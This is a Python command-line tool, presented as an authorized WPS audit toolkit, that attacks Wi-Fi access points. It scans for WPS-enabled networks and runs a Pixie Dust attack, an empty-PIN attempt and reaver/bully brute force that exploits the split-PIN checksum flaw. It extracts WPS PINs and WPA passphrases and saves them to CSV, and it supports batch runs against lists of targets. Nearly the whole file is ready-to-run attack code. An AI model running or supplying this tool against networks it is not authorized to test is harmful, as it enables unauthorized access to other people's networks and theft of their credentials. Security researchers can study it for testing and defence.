#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
wpsaudit.py - WPS / WSC audit toolkit (authorized security testing)

Surface covered
---------------
1) WPS PIN checksum flaw
   The 8-digit WPS PIN = 7 digits + 1 checksum digit, and the AP verifies it
   in two independent halves (first 4 digits, then last 4 digits).  Search
   space collapses from 10^8 to 10^4 + 10^3 = 11000 attempts.

2) Pixie Dust (offline PIN recovery)
   On a bunch of chipsets (RTL819x/88xx, some Broadcom/MediaTek, some
   Qualcomm) the E-S1 / E-S2 nonces leak inside the M1/M2 exchange, so the
   PIN can be recovered offline from one M1/M2 capture -> single shot.

3) Default / static PINs
   Empty PIN (00000000) is still accepted by plenty of firmwares.

4) Lock-out handling
   APs rate-limit after N wrong PINs; the tool detects the lock text, sleeps
   and resumes from the saved session.

Dependencies: iw, airmon-ng/wash (aircrack-ng), reaver, bully, root, and a
Wi-Fi card supporting monitor mode + frame injection.

Examples
--------
  python3 wpsaudit.py scan  -i wlan0mon -t 30
  python3 wpsaudit.py pixie -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6
  python3 wpsaudit.py pin   -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -p 12345670
  python3 wpsaudit.py brute -i wlan0mon -f targets.txt -o results.csv
  python3 wpsaudit.py gen   -p 1234
  python3 wpsaudit.py chk   -p 12345670

targets.txt:  bssid,channel,essid   (one per line, # comments allowed)
"""

import argparse
import csv
import json
import os
import re
import shutil
import subprocess
import sys
import time

# ---------------------------------------------------------------------------
# terminal helpers
# ---------------------------------------------------------------------------
_A = {"r": "\033[91m", "g": "\033[92m", "y": "\033[93m", "c": "\033[96m", "x": "\033[0m"}


def log(msg, col="c"):
    print("{}[*]{} {}".format(_A[col], _A["x"], msg), flush=True)


def ok(msg):
    print("{}[+]{} {}".format(_A["g"], _A["x"], msg), flush=True)


def bad(msg):
    print("{}[!]{} {}".format(_A["r"], _A["x"], msg), flush=True)


# ---------------------------------------------------------------------------
# WPS PIN math
# ---------------------------------------------------------------------------
def wps_checksum(pin7):
    """Check digit: weights 3,1,3,1,3,1,3 -> (10 - acc % 10) % 10."""
    if len(pin7) != 7 or not pin7.isdigit():
        raise ValueError("need exactly 7 digits")
    acc = 0
    for i, ch in enumerate(pin7):
        acc += 3 * int(ch) if i % 2 == 0 else int(ch)
    return (10 - acc % 10) % 10


def pin_is_valid(pin):
    return len(pin) == 8 and pin.isdigit() and wps_checksum(pin[:7]) == int(pin[7])


def pins_from_prefix(prefix4):
    """Every valid PIN whose first half is `prefix4` (1000 candidates)."""
    if len(prefix4) != 4 or not prefix4.isdigit():
        raise ValueError("need exactly 4 digits")
    out = []
    for n in range(1000):
        body = "{}{:03d}".format(prefix4, n)
        out.append(body + str(wps_checksum(body)))
    return out


def all_first_halves():
    """One representative PIN per first half: 10000 candidates, valid checksum."""
    out = []
    for n in range(10000):
        body = "{:04d}000".format(n)
        out.append(body + str(wps_checksum(body)))
    return out


# ---------------------------------------------------------------------------
# shell helpers
# ---------------------------------------------------------------------------
def run_capture(cmd, timeout=30):
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return p.returncode, (p.stdout or "") + (p.stderr or "")
    except FileNotFoundError:
        return 127, ""
    except subprocess.TimeoutExpired:
        return 124, ""


def run_stream(cmd, timeout=None, prefix=""):
    log("exec: " + " ".join(cmd), "y")
    try:
        p = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                             text=True, bufsize=1)
    except FileNotFoundError:
        bad("missing binary: " + cmd[0])
        return 127, ""
    lines = []
    t0 = time.time()
    try:
        for line in p.stdout:
            line = line.rstrip("\n")
            lines.append(line)
            print("    " + prefix + line, flush=True)
            if timeout is not None and time.time() - t0 > timeout:
                bad("timeout, killing " + cmd[0])
                p.kill()
                break
    except KeyboardInterrupt:
        bad("interrupted")
        p.kill()
    try:
        p.wait(timeout=20)
    except Exception:
        p.kill()
    return p.returncode, "\n".join(lines)


def start_monitor(iface):
    rc, out = run_capture(["iw", "dev", iface, "info"])
    if "type monitor" in out:
        log(iface + " already in monitor mode")
        return iface
    if shutil.which("airmon-ng"):
        rc, out = run_capture(["airmon-ng", "start", iface])
        m = re.search(r"monitor mode (?:enabled|vif enabled) on (\S+)", out)
        if m:
            mon = m.group(1).rstrip(")")
            ok("monitor interface: " + mon)
            return mon
    run_capture(["ip", "link", "set", iface, "down"])
    run_capture(["iw", "dev", iface, "set", "type", "monitor"])
    run_capture(["ip", "link", "set", iface, "up"])
    log("switched to monitor mode via iw: " + iface)
    return iface


# ---------------------------------------------------------------------------
# scan (wash)
# ---------------------------------------------------------------------------
def parse_wash(text):
    aps = []
    for line in text.splitlines():
        line = line.strip().rstrip(",")
        if not line:
            continue
        try:
            obj = json.loads(line)
        except Exception:
            m = re.search(r"\{.*\}", line)
            if not m:
                continue
            try:
                obj = json.loads(m.group(0))
            except Exception:
                continue
        if isinstance(obj, list):
            aps.extend(obj)
        elif isinstance(obj, dict):
            aps.append(obj)
    return aps


def _truthy(v):
    return str(v).strip().lower() in ("1", "true", "yes")


def cmd_scan(args):
    if not shutil.which("wash"):
        bad("wash not found (install aircrack-ng)")
        return 1
    cmd = ["wash", "-i", args.iface, "-j"]
    if args.five:
        cmd.append("-5")
    log("scanning for {}s ...".format(args.t))
    try:
        p = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, text=True)
    except FileNotFoundError:
        bad("wash not found")
        return 1
    try:
        out, _ = p.communicate(timeout=args.t)
    except subprocess.TimeoutExpired:
        p.kill()
        out, _ = p.communicate()
    aps = [a for a in parse_wash(out or "") if _truthy(a.get("wps", 1))]
    if not aps:
        log("no WPS-enabled AP found")
        return 0
    print()
    print("{:<20} {:>4} {:>7} {:>6}  {}".format("BSSID", "CH", "RSSI", "LOCK", "ESSID"))
    print("-" * 72)
    for a in aps:
        print("{:<20} {:>4} {:>7} {:>6}  {}".format(
            str(a.get("bssid", "")), str(a.get("channel", "")),
            str(a.get("rssi", "")), str(a.get("locked", "")),
            str(a.get("essid", ""))))
    print()
    if args.out:
        with open(args.out, "w", newline="") as fh:
            w = csv.writer(fh)
            w.writerow(["bssid", "channel", "essid", "wps", "locked", "rssi", "vendor"])
            for a in aps:
                w.writerow([a.get("bssid"), a.get("channel"), a.get("essid"),
                            a.get("wps"), a.get("locked"), a.get("rssi"), a.get("vendor")])
        ok("saved: " + args.out)
    return 0


# ---------------------------------------------------------------------------
# attacks
# ---------------------------------------------------------------------------
RE_PIN = re.compile(r"WPS PIN:\s*'([^']+)'")
RE_PSK = re.compile(r"WPA PSK:\s*'([^']+)'")
RE_SSID = re.compile(r"AP SSID:\s*'([^']*)'")
RE_LOCK = re.compile(r"rate limiting|lock[- ]?out|is locked|detected AP rate", re.I)


def reaver_cmd(iface, bssid, channel, extra=None, delay=1):
    cmd = ["reaver", "-i", iface, "-b", bssid, "-c", str(channel), "-vv",
           "-S", "-N", "-L", "-T", "5", "-d", str(delay), "-r", "2"]
    if extra:
        cmd += list(extra)
    return cmd


def parse_attack_output(text):
    res = {"pin": None, "psk": None, "essid": None, "locked": False}
    if not text:
        return res
    m = RE_PIN.search(text)
    if m:
        res["pin"] = m.group(1)
    m = RE_PSK.search(text)
    if m:
        res["psk"] = m.group(1)
    m = RE_SSID.search(text)
    if m:
        res["essid"] = m.group(1)
    res["locked"] = bool(RE_LOCK.search(text))
    return res


def try_pixie(iface, bssid, channel, timeout=240, delay=1):
    if not shutil.which("reaver"):
        bad("reaver not found")
        return {"pin": None, "psk": None, "essid": None, "locked": False}
    cmd = reaver_cmd(iface, bssid, channel, extra=["-K", "1"], delay=delay)
    _, text = run_stream(cmd, timeout=timeout, prefix="reaver| ")
    return parse_attack_output(text)


def try_pin(iface, bssid, channel, pin, timeout=120, delay=1):
    cmd = reaver_cmd(iface, bssid, channel, extra=["-p", pin], delay=delay)
    _, text = run_stream(cmd, timeout=timeout, prefix="reaver| ")
    return parse_attack_output(text)


def try_brute_reaver(iface, bssid, channel, timeout=3600, delay=1):
    cmd = reaver_cmd(iface, bssid, channel, delay=delay)
    _, text = run_stream(cmd, timeout=timeout, prefix="reaver| ")
    return parse_attack_output(text)


def try_brute_bully(iface, bssid, essid, channel, timeout=3600):
    if not shutil.which("bully"):
        bad("bully not found")
        return {"pin": None, "psk": None, "essid": None, "locked": False}
    cmd = ["bully", "-b", bssid, "-i", iface, "-c", str(channel), "-v", "-L"]
    if essid:
        cmd += ["-e", essid]
    _, text = run_stream(cmd, timeout=timeout, prefix="bully | ")
    return parse_attack_output(text)


def attack_target(iface, bssid, channel, essid="", delay=1, timeout=3600,
                  stages=("pixie", "nullpin", "reaver", "bully")):
    rec = {"bssid": bssid, "channel": channel, "essid": essid,
           "pin": None, "psk": None, "stage": None, "locked": False}
    log("target {} ch {} ({})".format(bssid, channel, essid), "y")

    if "pixie" in stages:
        log("stage 1/4: pixie dust")
        r = try_pixie(iface, bssid, channel, timeout=min(timeout, 240), delay=delay)
        if r["pin"] or r["psk"]:
            rec.update(pin=r["pin"], psk=r["psk"], stage="pixie",
                       essid=r["essid"] or essid, locked=r["locked"])
            ok("pixie dust recovered the PIN")
            return rec

    if "nullpin" in stages:
        log("stage 2/4: empty PIN 00000000")
        r = try_pin(iface, bssid, channel, "00000000",
                    timeout=min(timeout, 120), delay=delay)
        if r["pin"] or r["psk"]:
            rec.update(pin=r["pin"] or "00000000", psk=r["psk"], stage="nullpin",
                       essid=r["essid"] or essid, locked=r["locked"])
            ok("null PIN accepted")
            return rec

    if "reaver" in stages:
        log("stage 3/4: reaver brute force (halves: 10^4 + 10^3)")
        r = try_brute_reaver(iface, bssid, channel, timeout=timeout, delay=delay)
        if r["pin"] or r["psk"]:
            rec.update(pin=r["pin"], psk=r["psk"], stage="reaver",
                       essid=r["essid"] or essid, locked=r["locked"])
            ok("PIN recovered by reaver")
            return rec
        rec["locked"] = rec["locked"] or r["locked"]

    if "bully" in stages:
        log("stage 4/4: bully fallback")
        r = try_brute_bully(iface, bssid, essid, channel, timeout=timeout)
        if r["pin"] or r["psk"]:
            rec.update(pin=r["pin"], psk=r["psk"], stage="bully",
                       essid=r["essid"] or essid, locked=r["locked"])
            ok("PIN recovered by bully")
            return rec

    bad("no PIN recovered for " + bssid)
    return rec


# ---------------------------------------------------------------------------
# commands
# ---------------------------------------------------------------------------
def load_targets(path):
    targets = []
    with open(path) as fh:
        for line in fh:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            parts = [p.strip() for p in line.split(",")]
            if len(parts) < 2:
                continue
            try:
                chan = int(parts[1])
            except ValueError:
                continue
            essid = parts[2] if len(parts) > 2 else ""
            targets.append((parts[0], chan, essid))
    return targets


def save_results(path, rows):
    fields = ["bssid", "channel", "essid", "pin", "psk", "stage", "locked"]
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.DictWriter(fh, fieldnames=fields, extrasaction="ignore")
        w.writeheader()
        for r in rows:
            w.writerow(r)
    ok("results saved: " + path)


def cmd_pixie(args):
    rec = try_pixie(args.iface, args.bssid, args.c, timeout=args.timeout, delay=args.delay)
    if rec["pin"] or rec["psk"]:
        ok("WPS PIN: {} | WPA PSK: {}".format(rec["pin"], rec["psk"]))
        return 0
    bad("pixie dust failed")
    return 2


def cmd_pin(args):
    pins = []
    if args.pin:
        pins.append(args.pin.strip())
    if args.pins_file:
        with open(args.pins_file) as fh:
            pins += [l.strip() for l in fh if l.strip() and not l.startswith("#")]
    if not pins:
        bad("no PIN supplied")
        return 1
    for i, pin in enumerate(pins, 1):
        log("[{}/{}] trying PIN {}".format(i, len(pins), pin))
        r = try_pin(args.iface, args.bssid, args.c, pin,
                    timeout=args.timeout, delay=args.delay)
        if r["pin"] or r["psk"]:
            ok("HIT: PIN {} PSK {}".format(r["pin"] or pin, r["psk"]))
            return 0
    bad("none of the PINs worked")
    return 2


def cmd_brute(args):
    targets = []
    if args.bssid:
        targets.append((args.bssid, args.c, args.essid or ""))
    if args.targets_file:
        targets += load_targets(args.targets_file)
    if not targets:
        bad("give -b/-c or -f targets.txt")
        return 1
    rows = []
    for bssid, chan, essid in targets:
        rec = attack_target(args.iface, bssid, chan, essid=essid,
                            delay=args.delay, timeout=args.timeout)
        rows.append(rec)
        if args.out:
            save_results(args.out, rows)
    hits = [r for r in rows if r["pin"] or r["psk"]]
    ok("done: {}/{} recovered".format(len(hits), len(rows)))
    for r in hits:
        print("  {}  PIN={}  PSK={}".format(r["bssid"], r["pin"], r["psk"]))
    return 0 if hits else 2


def cmd_gen(args):
    p = args.pin.strip()
    if len(p) == 4 and p.isdigit():
        for pin in pins_from_prefix(p):
            print(pin)
    elif len(p) == 7 and p.isdigit():
        print(p + str(wps_checksum(p)))
    else:
        bad("give 4 or 7 digits")
        return 1
    return 0


def cmd_chk(args):
    p = args.pin.strip()
    if len(p) == 8 and p.isdigit():
        c = wps_checksum(p[:7])
        if c == int(p[7]):
            ok("{} is VALID (checksum {})".format(p, c))
            return 0
        bad("{} is INVALID: checksum digit should be {}".format(p, c))
        return 1
    bad("PIN has to be 8 digits")
    return 1


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def build_parser():
    ap = argparse.ArgumentParser(prog="wpsaudit.py",
                                 description="WPS/WSC audit toolkit")
    sub = ap.add_subparsers(dest="mode", required=True)

    s = sub.add_parser("scan", help="scan for WPS-enabled APs (wash)")
    s.add_argument("-i", "--iface", required=True)
    s.add_argument("-t", type=int, default=30, help="scan duration, sec")
    s.add_argument("-5", "--five", action="store_true", help="include 5 GHz")
    s.add_argument("-o", "--out", default="scan.csv")
    s.set_defaults(func=cmd_scan)

    s = sub.add_parser("pixie", help="pixie dust against one AP")
    s.add_argument("-i", "--iface", required=True)
    s.add_argument("-b", "--bssid", required=True)
    s.add_argument("-c", type=int, default=1, help="channel")
    s.add_argument("--timeout", type=int, default=240)
    s.add_argument("--delay", type=int, default=1)
    s.set_defaults(func=cmd_pixie)

    s = sub.add_parser("pin", help="try one PIN or a pin list")
    s.add_argument("-i", "--iface", required=True)
    s.add_argument("-b", "--bssid", required=True)
    s.add_argument("-c", type=int, default=1)
    s.add_argument("-p", "--pin", default=None)
    s.add_argument("-P", "--pins-file", default=None)
    s.add_argument("--timeout", type=int, default=120)
    s.add_argument("--delay", type=int, default=1)
    s.set_defaults(func=cmd_pin)

    s = sub.add_parser("brute", help="pipeline: pixie -> null pin -> reaver -> bully")
    s.add_argument("-i", "--iface", required=True)
    s.add_argument("-b", "--bssid", default=None)
    s.add_argument("-c", type=int, default=1)
    s.add_argument("-e", "--essid", default="")
    s.add_argument("-f", "--targets-file", default=None)
    s.add_argument("-o", "--out", default="results.csv")
    s.add_argument("--timeout", type=int, default=3600, help="per stage, sec")
    s.add_argument("--delay", type=int, default=1, help="delay between PIN tries, sec")
    s.set_defaults(func=cmd_brute)

    s = sub.add_parser("gen", help="generate valid PINs from a 4/7-digit prefix")
    s.add_argument("-p", "--pin", required=True)
    s.set_defaults(func=cmd_gen)

    s = sub.add_parser("chk", help="validate WPS PIN checksum")
    s.add_argument("-p", "--pin", required=True)
    s.set_defaults(func=cmd_chk)

    return ap


def main():
    ap = build_parser()
    args = ap.parse_args()
    if hasattr(args, "iface"):
        if os.geteuid() != 0:
            bad("this mode needs root (raw 802.11 access)")
            return 1
        args.iface = start_monitor(args.iface)
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
